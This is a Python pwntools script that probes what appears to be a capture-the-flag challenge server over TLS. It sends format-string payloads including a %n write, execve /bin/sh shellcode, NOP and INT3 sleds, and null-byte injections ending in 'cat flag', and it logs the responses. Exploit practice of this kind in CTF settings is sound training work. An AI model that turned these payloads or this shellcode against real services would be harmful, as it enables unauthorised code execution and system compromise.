#!/usr/bin/env python3
from pwn import *
import ssl
import socket

context.log_level = 'warn'
context.arch = 'amd64'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def test_payload(payload, desc):
    print(f"\n[*] {desc}")
    print(f"    Payload ({len(payload)} bytes): {repr(payload[:50])}")
    
    try:
        context_ssl = ssl.create_default_context()
        context_ssl.check_hostname = False
        context_ssl.verify_mode = ssl.CERT_NONE
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        sock.connect((HOST, PORT))
        
        ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)
        
        welcome = ssl_sock.recv(4096)
        ssl_sock.send(payload)
        
        all_data = b""
        try:
            while True:
                data = ssl_sock.recv(4096)
                if not data:
                    break
                all_data += data
        except:
            pass
        
        if all_data and (len(all_data) > 100 or b"0x" in all_data or b"flag" in all_data.lower()):
            print(f"    [+] Interesting ({len(all_data)} bytes):")
            print(all_data[:500].decode('latin-1', errors='ignore'))
        
        ssl_sock.close()
        return all_data
    except Exception as e:
        print(f"    [-] Error: {e}")
        return b""

print("="*60)
print("Testing Format String Vulnerabilities")
print("="*60)

# Format string payloads
fmt_strings = [
    b"%x %x %x %x\n",           # Print stack values (12 bytes)
    b"%p %p %p %p\n",           # Print pointers (13 bytes)
    b"%s\n",                    # Try to read string (3 bytes)
    b"%x"*10 + b"\n",           # Many %x (21 bytes, will be cut to 20)
    b"%p"*10 + b"\n",           # Many %p
    b"%n\n",                    # Write (dangerous)
    b"AAAA%p%p%p%p\n",          # Marker + pointers (14 bytes)
]

for fmt in fmt_strings:
    test_payload(fmt, f"Format string: {fmt[:20]}")

print("\n" + "="*60)
print("Testing Shellcode Execution")
print("="*60)

# Try basic shellcode (might be too short to be useful)
# execve("/bin/sh", NULL, NULL)
shellcode_sh = asm(shellcraft.sh())
print(f"Shellcode length: {len(shellcode_sh)} bytes")

if len(shellcode_sh) <= 20:
    test_payload(shellcode_sh + b"\n", "Shellcode: execve /bin/sh")
else:
    # Try a minimal shellcode
    minimal = b"\x90" * 10  # Just NOPs
    test_payload(minimal, "Minimal shellcode (NOPs)")

# Try sending shellcode without newline
test_payload(b"\x90" * 20, "20 NOPs")

# Try INT3 (breakpoint) to see if it crashes
test_payload(b"\xcc" * 20, "20 INT3 instructions")

print("\n" + "="*60)
print("Testing NULL byte injection")
print("="*60)

null_payloads = [
    b"\x00" * 20,              # All nulls
    b"cat flag\x00" + b"A"*10, # Null terminator mid-string
    b"\x00cat flag\n",         # Null at start
]

for payload in null_payloads:
    test_payload(payload, f"NULL bytes: {repr(payload[:20])}")

print("\n" + "="*60)
print("Maybe I'm overthinking - trying simple interactive session")
print("="*60)

# Maybe just connecting and sending newlines gives us something?
context_ssl = ssl.create_default_context()
context_ssl.check_hostname = False
context_ssl.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.settimeout(3)
sock.connect((HOST, PORT))

ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)

print("Connected, reading initial...")
data = ssl_sock.recv(4096)
print(f"  {data}")

print("Sending just newline...")
ssl_sock.send(b"\n")
try:
    data = ssl_sock.recv(4096)
    print(f"  Response: {data}")
except:
    print("  No response")

print("Sending empty (no data)...")
# Don't send anything, just wait
try:
    data = ssl_sock.recv(4096)
    print(f"  Response: {data}")
except:
    print("  Timeout")

ssl_sock.close()
